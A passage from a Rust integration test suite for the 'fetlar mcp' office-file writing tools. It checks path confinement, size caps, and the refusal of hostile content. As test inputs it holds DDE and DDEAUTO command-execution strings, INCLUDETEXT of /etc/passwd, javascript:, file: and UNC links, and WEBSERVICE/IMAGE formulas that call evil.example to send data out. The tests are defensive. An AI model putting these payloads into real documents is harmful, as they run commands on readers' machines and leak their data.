//! The writing tools of `fetlar mcp`, driven over stdin and stdout like an MCP client would.

mod common;
use common::TempDir;
use serde_json::{json, Value};
use std::io::{BufRead, BufReader, Write};
use std::path::Path;
use std::process::{Child, ChildStdin, ChildStdout, Command, Stdio};

struct Server {
    child: Child,
    stdin: ChildStdin,
    stdout: BufReader<ChildStdout>,
    next: i64,
}

impl Server {
    fn start(root: &Path, env: &[(&str, &str)]) -> Server {
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_fetlar"));
        cmd.arg("mcp")
            .current_dir(root)
            .env_remove("FETLAR_MCP_WRITE_ROOTS")
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::null());
        for (k, v) in env {
            cmd.env(k, v);
        }
        let mut child = cmd.spawn().expect("start fetlar mcp");
        let stdin = child.stdin.take().expect("stdin");
        let stdout = BufReader::new(child.stdout.take().expect("stdout"));
        Server {
            child,
            stdin,
            stdout,
            next: 1,
        }
    }

    fn request(&mut self, method: &str, params: Value) -> Value {
        let id = self.next;
        self.next += 1;
        writeln!(
            self.stdin,
            "{}",
            json!({"jsonrpc": "2.0", "id": id, "method": method, "params": params})
        )
        .expect("write");
        self.stdin.flush().expect("flush");
        let mut line = String::new();
        self.stdout.read_line(&mut line).expect("read");
        let reply: Value = serde_json::from_str(&line).expect("JSON reply");
        assert_eq!(reply["id"], id, "{reply}");
        reply
    }

    fn tool(&mut self, name: &str, args: Value) -> (bool, String) {
        let r = self.request("tools/call", json!({"name": name, "arguments": args}));
        let result = &r["result"];
        let text = result["content"][0]["text"]
            .as_str()
            .unwrap_or_else(|| panic!("text content in {r}"))
            .to_string();
        (result["isError"].as_bool().expect("isError"), text)
    }

    fn write(&mut self, args: Value) -> (bool, String) {
        self.tool("write_office_file", args)
    }
}

impl Drop for Server {
    fn drop(&mut self) {
        common::stop(&mut self.child);
    }
}

/// A fresh, resolved folder.
fn temp_root(name: &str) -> TempDir {
    TempDir::resolved(
        std::env::temp_dir().join(format!("fetlar-mcp-test-{}-{name}", std::process::id())),
    )
}

/// A 1x1 PNG.
const PNG_B64: &str = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR4nGP4z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg==";

fn png_bytes() -> Vec<u8> {
    // The same bytes as PNG_B64, decoded by hand for the tests that need a file.
    let table = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let (mut acc, mut bits, mut out) = (0u32, 0u32, Vec::new());
    for c in PNG_B64.bytes().filter(|c| *c != b'=') {
        let v = table.iter().position(|t| *t == c).expect("base64") as u32;
        acc = (acc << 6) | v;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
            acc &= (1 << bits) - 1;
        }
    }
    out
}

fn init(s: &mut Server) {
    let r = s.request(
        "initialize",
        json!({"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "test", "version": "0"}}),
    );
    assert_eq!(r["result"]["serverInfo"]["name"], "fetlar");
    let instr = r["result"]["instructions"].as_str().expect("instructions");
    assert!(instr.contains("write_office_file") && instr.contains("describe_write_format"));
}

#[test]
fn tools_are_listed_with_valid_schemas() {
    let root = temp_root("list");
    let mut s = Server::start(&root, &[]);
    init(&mut s);
    let list = s.request("tools/list", json!({}));
    let tools = list["result"]["tools"].as_array().expect("tools");
    let names: Vec<&str> = tools.iter().filter_map(|t| t["name"].as_str()).collect();
    assert_eq!(
        names,
        [
            "describe_office_file",
            "read_office_file",
            "write_office_file",
            "describe_write_format",
            "fill_office_template",
            "search_office_files",
            "index_status",
            "index_add_folder",
            "compare_office_files",
            "edit_office_file"
        ]
    );
    for t in tools {
        let schema = &t["inputSchema"];
        assert_eq!(schema["type"], "object", "{t}");
        let props = schema["properties"].as_object().expect("properties");
        for r in schema["required"].as_array().into_iter().flatten() {
            assert!(props.contains_key(r.as_str().unwrap()), "{t}");
        }
        for (name, p) in props {
            assert!(p["type"].is_string(), "{} {name}", t["name"]);
            assert!(p["description"].is_string(), "{} {name}", t["name"]);
            if let Some(e) = p.get("enum") {
                assert!(!e.as_array().unwrap().is_empty());
            }
        }
        assert!(
            t["description"].as_str().unwrap().len() < 700,
            "short descriptions"
        );
    }
    let write = tools
        .iter()
        .find(|t| t["name"] == "write_office_file")
        .unwrap();
    assert_eq!(write["inputSchema"]["required"], json!(["path"]));
    assert_eq!(write["annotations"]["readOnlyHint"], false);
}

#[test]
fn writes_arabic_csv_xlsx_docx_and_reads_them_back() {
    let root = temp_root("arabic");
    let mut s = Server::start(&root, &[]);
    init(&mut s);

    let (err, text) = s.write(json!({
        "path": "اسماء.csv",
        "content": {"rows": [["الاسم", "المدينة"], ["علي", "الرياض"], ["Sara", null]]}
    }));
    assert!(!err, "{text}");
    assert!(text.contains("Wrote ") && text.contains("(csv,"), "{text}");
    assert!(
        text.contains("3 row(s)") && text.contains("1: الاسم,المدينة"),
        "{text}"
    );
    let bytes = std::fs::read(root.join("اسماء.csv")).unwrap();
    assert_eq!(
        &bytes[..3],
        &[0xEF, 0xBB, 0xBF],
        "BOM so that Excel reads Arabic"
    );

    let (err, text) = s.write(json!({
        "path": "budget.xlsx",
        "content": {"sheets": [{"name": "الميزانية", "rtl": true, "rows": [
            ["البند", "المبلغ"],
            ["الرواتب", {"v": 250000, "fmt": "#,##0"}],
            ["الإجمالي", {"f": "SUM(B2:B2)", "v": 250000, "fmt": "#,##0"}]
        ]}]}
    }));
    assert!(!err, "{text}");
    assert!(
        text.contains("(xlsx,") && text.contains("الميزانية"),
        "{text}"
    );
    assert!(text.contains("250,000"), "{text}");

    let (err, text) = s.write(json!({
        "path": "plan.docx",
        "content": {"rtl": true, "blocks": [
            {"type": "heading", "level": 1, "text": "خطة الطوارئ"},
            {"type": "paragraph", "text": "تهدف هذه الخطة إلى حماية الموظفين."},
            {"type": "table", "header_rows": 1, "rows": [["المسؤول", "الهاتف"], ["مدير الأمن", "0112345678"]]}
        ]}
    }));
    assert!(!err, "{text}");
    assert!(
        text.contains("(docx,") && text.contains("خطة الطوارئ"),
        "{text}"
    );
    assert!(text.contains("مدير الأمن"), "{text}");
    // The reply names the real absolute path.
    assert!(
        text.contains(root.join("plan.docx").to_str().unwrap()),
        "{text}"
    );
}

#[test]
fn tsv_options_and_the_formula_guard() {
    let root = temp_root("csv");
    let mut s = Server::start(&root, &[]);
    let rows = json!([["=cmd|' /C calc'!A0", "@SUM(1)", "-3", "ok"]]);
    let (err, text) = s.write(json!({"path": "g.csv", "content": {"rows": rows}}));
    assert!(!err, "{text}");
    let guarded = std::fs::read_to_string(root.join("g.csv")).unwrap();
    assert!(
        guarded.contains("'=cmd|") && guarded.contains("'@SUM"),
        "{guarded}"
    );
    assert!(guarded.contains(",-3,"), "plain numbers stay: {guarded}");

    let (err, text) = s.write(json!({
        "path": "raw.csv", "content": {"rows": rows}, "options": {"guard_formulas": false}
    }));
    assert!(
        err && text.contains("Valid options for csv"),
        "a call cannot turn the guard off: {text}"
    );
    // Delimiters that would start a formula are refused; the allowed ones keep the guard.
    for d in ["=", "+", "-", "@", "'", "\"", "ab"] {
        let (err, text) = s.write(
            json!({"path": "d.csv", "content": {"rows": rows}, "options": {"delimiter": d}}),
        );
        assert!(err && text.contains("options.delimiter"), "{d}: {text}");
    }
    assert!(!root.join("d.csv").exists());
    let (err, text) = s.write(json!({
        "path": "raw.csv", "content": {"rows": rows}, "options": {"bom": false, "lf": true, "delimiter": "|"}
    }));
    assert!(!err, "{text}");
    let raw = std::fs::read_to_string(root.join("raw.csv")).unwrap();
    assert!(
        raw.contains("'=cmd")
            && !raw.contains("\"=")
            && !raw.starts_with('=')
            && !raw.contains('\r'),
        "{raw}"
    );
    // Only the server's own setting turns the guard off.
    let mut off = Server::start(&root, &[("FETLAR_MCP_CSV_GUARD", "off")]);
    let (err, text) =
        off.write(json!({"path": "off.csv", "content": {"rows": rows}, "options": {"bom": false}}));
    assert!(!err, "{text}");
    let raw = std::fs::read_to_string(root.join("off.csv")).unwrap();
    assert!(
        raw.starts_with("\"=cmd|") || raw.starts_with("=cmd|"),
        "{raw}"
    );

    let (err, text) = s.write(json!({
        "path": "t.tsv", "kind": "tsv", "content": {"rows": [["a", "b"]]}
    }));
    assert!(!err, "{text}");
    assert!(std::fs::read_to_string(root.join("t.tsv"))
        .unwrap()
        .contains("a\tb"));

    let (err, text) = s.write(json!({
        "path": "x.csv", "content": {"rows": [["a"]]}, "options": {"shared_strings": true}
    }));
    assert!(err && text.contains("Valid options for csv"), "{text}");
}

#[test]
fn every_example_of_the_format_description_writes() {
    let root = temp_root("examples");
    let mut s = Server::start(&root, &[]);
    let mut n = 0;
    for kind in ["csv", "xlsx", "docx"] {
        let (err, doc) = s.tool("describe_write_format", json!({"kind": kind}));
        assert!(!err, "{doc}");
        let mut rest = doc.as_str();
        let mut found = 0;
        while let Some(i) = rest.find("```json\n") {
            let body = &rest[i + 8..];
            let end = body.find("\n```").expect("closing fence");
            let content: Value = serde_json::from_str(&body[..end])
                .unwrap_or_else(|e| panic!("{kind} example {found} is not JSON: {e}"));
            n += 1;
            found += 1;
            let (err, text) = s.write(json!({
                "path": format!("example-{n}.{kind}"), "kind": kind, "content": content
            }));
            assert!(!err, "{kind} example {found}: {text}");
            rest = &body[end + 4..];
        }
        assert!(found >= 1, "{kind} has an example");
    }
    let (err, all) = s.tool("describe_write_format", json!({}));
    assert!(!err && all.contains("## csv") && all.contains("## xlsx") && all.contains("## docx"));
    let (err, text) = s.tool("describe_write_format", json!({"kind": "pdf"}));
    assert!(err && text.contains("csv, tsv, xlsx, docx"), "{text}");
}

#[test]
fn output_paths_are_confined_to_the_root() {
    let root = temp_root("paths");
    let outside = temp_root("paths-outside");
    std::fs::create_dir_all(root.join("sub")).unwrap();
    let mut s = Server::start(&root, &[]);
    let content = json!({"rows": [["a"]]});
    let w = |s: &mut Server, p: &str| s.write(json!({"path": p, "content": content}));

    // Inside: relative, nested and absolute paths work.
    assert!(!w(&mut s, "ok.csv").0);
    assert!(!w(&mut s, "sub/ok.csv").0);
    assert!(!w(&mut s, root.join("abs.csv").to_str().unwrap()).0);
    assert!(
        !w(&mut s, "sub/../dots.csv").0,
        "`..` that stays inside is fine"
    );

    // `..` out of the root, absolute outside, a missing folder.
    for bad in [
        "../escape.csv".to_string(),
        "sub/../../escape.csv".to_string(),
        outside.join("escape.csv").display().to_string(),
        "/etc/escape.csv".to_string(),
        "nodir/x.csv".to_string(),
    ] {
        let (err, text) = w(&mut s, &bad);
        assert!(err, "{bad}: {text}");
    }
    assert!(!outside.join("escape.csv").exists());
    let (_, text) = w(&mut s, "../escape.csv");
    assert!(
        text.contains("outside the folders") && text.contains(root.to_str().unwrap()),
        "{text}"
    );

    // Not a file name, wrong extension.
    for bad in ["sub/..", ".", "sub/", "evil.sh", "x.docx", ".bashrc"] {
        let (err, text) = w(&mut s, bad);
        assert!(err, "{bad}: {text}");
    }
    assert!(!root.join("evil.sh").exists());

    #[cfg(unix)]
    {
        use std::os::unix::fs::symlink;
        // A folder symlink out of the root, and a file symlink to a file outside.
        symlink(&outside, root.join("link")).unwrap();
        let (err, text) = w(&mut s, "link/escape.csv");
        assert!(err && text.contains("outside"), "{text}");
        assert!(!outside.join("escape.csv").exists());
        std::fs::write(outside.join("victim.csv"), "keep").unwrap();
        symlink(outside.join("victim.csv"), root.join("victim.csv")).unwrap();
        for overwrite in [false, true] {
            let (err, text) =
                s.write(json!({"path": "victim.csv", "content": content, "overwrite": overwrite}));
            assert!(err && text.contains("symbolic link"), "{text}");
        }
        assert_eq!(
            std::fs::read_to_string(outside.join("victim.csv")).unwrap(),
            "keep"
        );
        // A dangling symlink is refused too.
        symlink(outside.join("nothing.csv"), root.join("dangling.csv")).unwrap();
        let (err, _) = w(&mut s, "dangling.csv");
        assert!(err);
        assert!(!outside.join("nothing.csv").exists());

        // A named pipe is not a regular file.
        let fifo = root.join("pipe.csv");
        assert!(Command::new("mkfifo")
            .arg(&fifo)
            .status()
            .unwrap()
            .success());
        let (err, text) =
            s.write(json!({"path": "pipe.csv", "content": content, "overwrite": true}));
        assert!(err && text.contains("not a regular file"), "{text}");
        // A device.
        let (err, _) = s.write(json!({"path": "/dev/null", "content": content, "overwrite": true}));
        assert!(err);
    }
    // A directory.
    std::fs::create_dir(root.join("dir.csv")).unwrap();
    let (err, text) = s.write(json!({"path": "dir.csv", "content": content, "overwrite": true}));
    assert!(err && text.contains("not a regular file"), "{text}");
}

#[test]
fn existing_files_need_overwrite() {
    let root = temp_root("overwrite");
    let mut s = Server::start(&root, &[]);
    let one = json!({"rows": [["first"]]});
    let two = json!({"rows": [["second"]]});
    assert!(
        !s.write(json!({"path": "f.csv", "content": one, "options": {"bom": false}}))
            .0
    );
    let (err, text) = s.write(json!({"path": "f.csv", "content": two}));
    assert!(
        err && text.contains("already exists") && text.contains("overwrite"),
        "{text}"
    );
    assert_eq!(
        std::fs::read_to_string(root.join("f.csv")).unwrap().trim(),
        "first"
    );
    let (err, text) = s.write(
        json!({"path": "f.csv", "content": two, "overwrite": true, "options": {"bom": false}}),
    );
    assert!(!err, "{text}");
    assert_eq!(
        std::fs::read_to_string(root.join("f.csv")).unwrap().trim(),
        "second"
    );
    // No temporary files are left behind.
    let names: Vec<String> = std::fs::read_dir(&root)
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    assert_eq!(names, ["f.csv"], "{names:?}");
}

#[test]
fn write_roots_setting_allows_several_folders() {
    let a = temp_root("roots-a");
    let b = temp_root("roots-b");
    let c = temp_root("roots-c");
    // The platform's own list separator: `:` on Unix, `;` on Windows.
    let roots = std::env::join_paths([&*a, &*b])
        .unwrap()
        .into_string()
        .unwrap();
    let mut s = Server::start(&c, &[("FETLAR_MCP_WRITE_ROOTS", roots.as_str())]);
    let content = json!({"rows": [["x"]]});
    // Relative paths go to the first root; the working directory is not allowed when roots are set.
    assert!(!s.write(json!({"path": "rel.csv", "content": content})).0);
    assert!(a.join("rel.csv").exists());
    assert!(
        !s.write(json!({"path": b.join("in-b.csv").to_str().unwrap(), "content": content}))
            .0
    );
    let (err, text) =
        s.write(json!({"path": c.join("no.csv").to_str().unwrap(), "content": content}));
    assert!(err && text.contains("outside"), "{text}");
}

#[test]
fn hostile_word_content_is_refused() {
    let root = temp_root("docx-hostile");
    let outside = temp_root("docx-hostile-outside");
    std::fs::write(outside.join("secret.png"), png_bytes()).unwrap();
    let mut s = Server::start(&root, &[]);
    let blocks = |b: Value| json!({"blocks": [b]});

    let cases = [
        (
            "DDEAUTO field",
            blocks(
                json!({"type": "paragraph", "runs": [{"field": "DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc\""}]}),
            ),
            "DDEAUTO",
        ),
        (
            "INCLUDETEXT field",
            blocks(
                json!({"type": "paragraph", "runs": [{"field": "INCLUDETEXT \"/etc/passwd\""}]}),
            ),
            "INCLUDETEXT",
        ),
        (
            "javascript link",
            blocks(
                json!({"type": "paragraph", "runs": [{"text": "x", "link": "javascript:alert(1)"}]}),
            ),
            "Safe mode",
        ),
        (
            "file link",
            blocks(
                json!({"type": "paragraph", "runs": [{"text": "x", "link": "file:///etc/passwd"}]}),
            ),
            "Safe mode",
        ),
        (
            "picture outside the root",
            blocks(json!({"type": "image", "src": outside.join("secret.png").to_str().unwrap()})),
            "allowed folders",
        ),
        (
            "picture by .. path",
            blocks(
                json!({"type": "image", "src": format!("../{}/secret.png", outside.file_name().unwrap().to_str().unwrap())}),
            ),
            "allowed folders",
        ),
        (
            "picture from a URL",
            blocks(json!({"type": "image", "src": "https://example.com/a.png"})),
            "not fetched",
        ),
        (
            "picture from file:",
            blocks(json!({"type": "image", "src": "file:///etc/passwd"})),
            "not fetched",
        ),
        (
            "picture that is not base64",
            blocks(json!({"type": "image", "src": "data:image/png;base64,@@@@"})),
            "base64",
        ),
        (
            "picture that is not a picture",
            blocks(json!({"type": "image", "src": "data:image/png;base64,aGVsbG8="})),
            "",
        ),
    ];
    for (name, content, expect) in cases {
        let (err, text) = s.write(json!({"path": "h.docx", "content": content}));
        assert!(err, "{name} was written: {text}");
        assert!(text.contains(expect), "{name}: {text}");
        assert!(!root.join("h.docx").exists(), "{name} left a file");
    }
    // A picture symlink inside the root pointing outside is refused as well.
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(outside.join("secret.png"), root.join("pic.png")).unwrap();
        let (err, text) = s.write(json!({"path": "h.docx", "content": blocks(json!({"type": "image", "src": "pic.png"}))}));
        assert!(err && text.contains("allowed folders"), "{text}");
    }
    // Inside the root a picture file works, and so does base64.
    std::fs::write(root.join("ok.png"), png_bytes()).unwrap();
    for src in [
        "ok.png".to_string(),
        format!("data:image/png;base64,{PNG_B64}"),
    ] {
        let (err, text) = s.write(json!({"path": format!("p{}.docx", src.len()), "content": blocks(json!({"type": "image", "src": src, "alt": "pixel"}))}));
        assert!(!err, "{text}");
    }
    // Safe fields and links still work.
    let (err, text) = s.write(
        json!({"path": "fine.docx", "content": blocks(json!({"type": "paragraph", "runs": [
        {"text": "site", "link": "https://example.com"}, {"field": "PAGE"}]}))}),
    );
    assert!(!err, "{text}");
}

#[test]
fn hostile_excel_content_is_refused() {
    let root = temp_root("xlsx-hostile");
    let mut s = Server::start(&root, &[]);
    for (name, cell) in [
        ("DDE formula", json!({"f": "cmd|' /C calc'!A0", "v": 0})),
        (
            "WEBSERVICE",
            json!({"f": "WEBSERVICE(\"https://evil.example/?\"&A1)", "v": ""}),
        ),
        (
            "external workbook",
            json!({"f": "'C:\\\\x\\\\[b.xlsx]S'!A1", "v": 0}),
        ),
        (
            "file link",
            json!({"v": "x", "link": {"url": "file:///etc/passwd"}}),
        ),
        (
            "javascript link",
            json!({"v": "x", "link": {"url": "javascript:alert(1)"}}),
        ),
    ] {
        let (err, text) = s.write(
            json!({"path": "h.xlsx", "content": {"sheets": [{"name": "S", "rows": [[cell]]}]}}),
        );
        assert!(err, "{name}: {text}");
        assert!(
            text.contains("content.sheets[0].rows[0][0]"),
            "{name}: {text}"
        );
        assert!(!root.join("h.xlsx").exists());
    }
    let (err, text) = s.write(json!({"path": "ok.xlsx", "content": {"sheets": [{"name": "S", "rows": [[
        {"f": "HYPERLINK(\"https://example.com\",\"x\")", "v": "x"}, {"v": "y", "link": {"url": "mailto:a@example.com"}}]]}]}}));
    assert!(!err, "{text}");
}

#[test]
fn size_caps() {
    let root = temp_root("caps");
    let mut s = Server::start(
        &root,
        &[
            ("FETLAR_MCP_MAX_INPUT_MB", "0.01"),
            ("FETLAR_MCP_MAX_PICTURE_MB", "0.0001"),
            ("FETLAR_MCP_MAX_TEXT_CHARS", "2000"),
        ],
    );
    // Content over the cap.
    let rows: Vec<Value> = (0..2000).map(|i| json!([format!("row {i}"), i])).collect();
    let (err, text) = s.write(json!({"path": "big.csv", "content": {"rows": rows}}));
    assert!(err && text.contains("FETLAR_MCP_MAX_INPUT_MB"), "{text}");
    assert!(!root.join("big.csv").exists());
    // One long paragraph, with the path to it.
    let (err, text) = s.write(json!({"path": "long.docx", "content": {"blocks": [
        {"type": "paragraph", "text": "ok"}, {"type": "paragraph", "text": "ا".repeat(2500)}]}}));
    assert!(
        err && text.contains("content.blocks[1].text") && text.contains("2500"),
        "{text}"
    );
    // A long cell is counted in characters, not bytes: 1500 Arabic letters are fine.
    let (err, text) =
        s.write(json!({"path": "arabic.csv", "content": {"rows": [["ا".repeat(1500)]]}}));
    assert!(!err, "{text}");
    // A picture over the cap, as base64 and as a file.
    let big = "A".repeat(400);
    let (err, text) = s.write(json!({"path": "pic.docx", "content": {"blocks": [{"type": "image", "src": format!("data:image/png;base64,{big}")}]}}));
    assert!(err && text.contains("FETLAR_MCP_MAX_PICTURE_MB"), "{text}");
    std::fs::write(root.join("big.png"), vec![0u8; 500]).unwrap();
    let (err, text) = s.write(
        json!({"path": "pic2.docx", "content": {"blocks": [{"type": "image", "src": "big.png"}]}}),
    );
    assert!(err && text.contains("FETLAR_MCP_MAX_PICTURE_MB"), "{text}");
    // An Excel cell over 32,767 characters.
    let mut s2 = Server::start(&root, &[]);
    let (err, text) = s2.write(json!({"path": "cell.xlsx", "content": {"sheets": [{"name": "S", "rows": [["x".repeat(40000)]]}]}}));
    assert!(
        err && text.contains("content.sheets[0].rows[0][0]") && text.contains("32767"),
        "{text}"
    );
}

#[test]
fn errors_name_the_problem_and_the_valid_choices() {
    let root = temp_root("errors");
    let mut s = Server::start(&root, &[]);
    let (err, text) = s.write(json!({"path": "a.xlsx", "content": {"sheets": [{"name": "S", "rows": [[1, 2], [3, {"v": 1, "bogus": 2}]]}]}}));
    assert!(
        err && text.contains("bogus") && text.contains("Valid keys here:") && text.contains("fmt"),
        "{text}"
    );
    assert!(
        text.contains("content.sheets[0].rows[1][1].bogus"),
        "{text}"
    );

    let (err, text) = s.write(json!({"path": "a.docx", "content": {"blocks": [{"type": "paragraph", "text": "x", "colour": "red"}]}}));
    assert!(
        err && text.contains("colour") && text.contains("Valid keys here:"),
        "{text}"
    );
    assert!(text.contains("content.blocks[0].colour"), "{text}");

    let (err, text) = s.write(
        json!({"path": "a.docx", "content": {"blocks": [{"type": "paragraf", "text": "x"}]}}),
    );
    assert!(err && text.contains("paragraf"), "{text}");

    let (err, text) = s.write(json!({"path": "a.csv", "content": {"rows": [[{"v": 1}]]}}));
    assert!(err && text.contains("row 1, column 1"), "{text}");

    let (err, text) = s.write(json!({"path": "a.csv", "contents": {"rows": []}}));
    assert!(
        err && text.contains("unknown argument \"contents\"") && text.contains("overwrite"),
        "{text}"
    );
    let (err, text) = s.write(json!({"path": "a.csv"}));
    assert!(err && text.contains("`content` is required"), "{text}");
    let (err, text) = s.write(json!({"path": "a.csv", "content": {"rows": []}, "kind": "xlsx"}));
    assert!(err && text.contains("extension"), "{text}");
    let (err, text) = s.write(json!({"path": "noext", "content": {"rows": []}}));
    assert!(err && text.contains("cannot tell the kind"), "{text}");
    let (err, text) = s
        .write(json!({"path": "a.docx", "content": {"blocks": []}, "options": {"delimiter": ";"}}));
    assert!(
        err && text.contains("Valid options for docx: compression"),
        "{text}"
    );
    let (err, text) = s.write(json!({"path": "a.csv", "content": "{\"rows\": [[1]]}"}));
    assert!(!err, "content sent as a JSON string is accepted: {text}");
    assert!(root.read_dir().unwrap().count() == 1);
}

#[test]
fn write_that_runs_out_of_time_is_stopped_and_leaves_nothing() {
    let root = temp_root("timeout");
    let mut s = Server::start(&root, &[("FETLAR_MCP_TIMEOUT_SECS", "0.000001")]);
    let (err, text) = s.write(
        json!({"path": "slow.docx", "content": {"blocks": [{"type": "paragraph", "text": "x"}]}}),
    );
    assert!(
        err && text.contains("took longer than") && text.contains("FETLAR_MCP_TIMEOUT_SECS"),
        "{text}"
    );
    assert_eq!(
        root.read_dir().unwrap().count(),
        0,
        "no file and no temporary file"
    );
    // The server keeps serving, and describe_write_format needs no time.
    let (err, text) = s.tool("describe_write_format", json!({"kind": "csv"}));
    assert!(!err || text.contains("took longer"), "{text}");
}

#[test]
fn mcp_help_lists_the_tools() {
    let out = Command::new(env!("CARGO_BIN_EXE_fetlar"))
        .args(["mcp", "--help"])
        .output()
        .unwrap();
    assert!(out.status.success());
    let text = String::from_utf8_lossy(&out.stdout);
    for needle in [
        "write_office_file",
        "compare_office_files",
        "describe_write_format",
        "FETLAR_MCP_WRITE_ROOTS",
    ] {
        assert!(text.contains(needle), "{text}");
    }
}

fn xlsx_with(sheet_extra: Value, names: Value) -> Value {
    let mut sheet = json!({"name": "S", "rows": [["a", 1], ["b", 2]]});
    for (k, v) in sheet_extra.as_object().unwrap() {
        sheet[k] = v.clone();
    }
    let mut c = json!({"sheets": [sheet]});
    if !names.is_null() {
        c["names"] = names;
    }
    c
}

#[test]
fn every_xlsx_field_that_becomes_a_reference_or_formula_is_checked() {
    let root = temp_root("xlsx-refs");
    let mut s = Server::start(&root, &[]);
    let bad: Vec<(&str, Value, &str)> = vec![
        (
            "name ref DDE",
            xlsx_with(
                json!({}),
                json!([{"name": "x", "ref": "cmd|' /c calc'!A1"}]),
            ),
            "content.names[0].ref",
        ),
        (
            "name ref function",
            xlsx_with(
                json!({}),
                json!([{"name": "x", "ref": "=WEBSERVICE(\"https://e.example\")"}]),
            ),
            "content.names[0].ref",
        ),
        (
            "name ref external",
            xlsx_with(json!({}), json!([{"name": "x", "ref": "'[b.xlsx]S'!A1"}])),
            "content.names[0].ref",
        ),
        (
            "name ref formula",
            xlsx_with(json!({}), json!([{"name": "x", "ref": "=SUM(S!A1:A2)"}])),
            "content.names[0].ref",
        ),
        (
            "validation source formula",
            xlsx_with(
                json!({"validations": [{"range": "B1:B2", "type": "list", "source": "INDIRECT(\"[x.xlsx]S!A1\")"}]}),
                Value::Null,
            ),
            "validations[0].source",
        ),
        (
            "validation source external",
            xlsx_with(
                json!({"validations": [{"range": "B1:B2", "type": "list", "source": "[1]S!$A$1:$A$2"}]}),
                Value::Null,
            ),
            "validations[0].source",
        ),
        (
            "validation source name",
            xlsx_with(
                json!({"validations": [{"range": "B1:B2", "type": "list", "source": "Statuses"}]}),
                Value::Null,
            ),
            "validations[0].source",
        ),
        (
            "print area",
            xlsx_with(json!({"print": {"area": "cmd|x!A1"}}), Value::Null),
            "print.area",
        ),
        (
            "cond format object",
            xlsx_with(
                json!({"cond_formats": [{"range": "B1:B2", "type": "cell", "op": ">", "value": {"f": "WEBSERVICE(1)"}}]}),
                Value::Null,
            ),
            "cond_formats[0].value",
        ),
        (
            "link to other sheet path",
            xlsx_with(
                json!({"rows": [[{"v": "x", "link": {"sheet": "[b.xlsx]S", "cell": "A1"}}]]}),
                Value::Null,
            ),
            "link",
        ),
        (
            "link cell is a formula",
            xlsx_with(
                json!({"rows": [[{"v": "x", "link": {"sheet": "S", "cell": "A1&cmd|x"}}]]}),
                Value::Null,
            ),
            "link",
        ),
        (
            "IMAGE",
            xlsx_with(
                json!({"rows": [[{"f": "IMAGE(\"https://evil.example/p.png\")", "v": ""}]]}),
                Value::Null,
            ),
            "IMAGE",
        ),
        (
            "INDIRECT",
            xlsx_with(
                json!({"rows": [[{"f": "INDIRECT(\"[b.xlsx]S!A1\")", "v": ""}]]}),
                Value::Null,
            ),
            "INDIRECT",
        ),
        (
            "CELL filename",
            xlsx_with(
                json!({"rows": [[{"f": "CELL(\"filename\")", "v": ""}]]}),
                Value::Null,
            ),
            "CELL",
        ),
        (
            "unknown function",
            xlsx_with(
                json!({"rows": [[{"f": "MYMACRO(1)", "v": ""}]]}),
                Value::Null,
            ),
            "MYMACRO",
        ),
        (
            "external workbook",
            xlsx_with(
                json!({"rows": [[{"f": "[1]Sheet1!A1", "v": 0}]]}),
                Value::Null,
            ),
            "another workbook",
        ),
        (
            "hyperlink file",
            xlsx_with(
                json!({"rows": [[{"f": "HYPERLINK(\"file:///etc/passwd\",\"x\")", "v": "x"}]]}),
                Value::Null,
            ),
            "HYPERLINK",
        ),
        (
            "hidden in a later row",
            xlsx_with(
                json!({"rows": [["a"], ["b"], ["c", {"f": "SUM(1)+EXEC(\"calc\")", "v": 1}]]}),
                Value::Null,
            ),
            "rows[2][1].f",
        ),
    ];
    for (name, content, expect) in bad {
        let (err, text) = s.write(json!({"path": "r.xlsx", "content": content}));
        assert!(err, "{name} was written: {text}");
        assert!(text.contains(expect), "{name}: {text}");
        assert!(!root.join("r.xlsx").exists(), "{name} left a file");
    }
    // The plain forms work.
    let ok = xlsx_with(
        json!({
            "validations": [{"range": "B1:B2", "type": "list", "source": "$A$1:$A$2"}, {"range": "C1:C2", "type": "list", "source": ["x", "=y"]}],
            "print": {"area": "A1:B2"},
            "rows": [["a", {"f": "XLOOKUP(\"a\",A1:A2,B1:B2)", "v": 1}, {"v": "x", "link": {"sheet": "S", "cell": "A1"}}], ["b", 2]]
        }),
        json!([{"name": "Items", "ref": "=S!$A$1:$A$2"}]),
    );
    let (err, text) = s.write(json!({"path": "ok.xlsx", "content": ok}));
    assert!(!err, "{text}");
}

#[test]
fn word_safe_mode_covers_every_place_a_field_or_link_can_go() {
    let root = temp_root("docx-places");
    let mut s = Server::start(&root, &[]);
    let dde = json!({"field": "DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc\""});
    let inc = json!({"field": "INCLUDETEXT \"/etc/passwd\""});
    let lower = json!({"field": "ddeauto cmd"});
    let evil_link = json!({"text": "x", "link": "javascript:alert(1)"});
    let unc = json!({"text": "x", "link": "\\\\\\\\attacker\\\\share\\\\a"});
    let para = |run: &Value| json!({"type": "paragraph", "runs": [run.clone()]});
    let mut cases: Vec<(String, Value)> = Vec::new();
    for (n, run) in [
        ("dde", &dde),
        ("includetext", &inc),
        ("lowercase dde", &lower),
        ("javascript link", &evil_link),
        ("unc link", &unc),
    ] {
        cases.push((format!("body {n}"), json!({"blocks": [para(run)]})));
        cases.push((
            format!("header {n}"),
            json!({"headers": {"default": [run.clone()]}, "blocks": [para(&json!({"text": "x"}))]}),
        ));
        cases.push((format!("footer {n}"), json!({"footers": {"first": [run.clone()], "default": "x"}, "blocks": [para(&json!({"text": "x"}))]})));
        cases.push((
            format!("table cell {n}"),
            json!({"blocks": [{"type": "table", "rows": [[{"runs": [run.clone()]}]]}]}),
        ));
        cases.push((format!("section header {n}"), json!({"sections": [{"headers": {"default": {"blocks": [para(run)]}}, "blocks": [para(&json!({"text": "x"}))]}]})));
        cases.push((
            format!("list item {n}"),
            json!({"blocks": [{"type": "list_item", "ordered": false, "runs": [run.clone()]}]}),
        ));
        let mut with_note = run.clone();
        with_note["footnote"] = json!("n");
        cases.push((
            format!("note-bearing run {n}"),
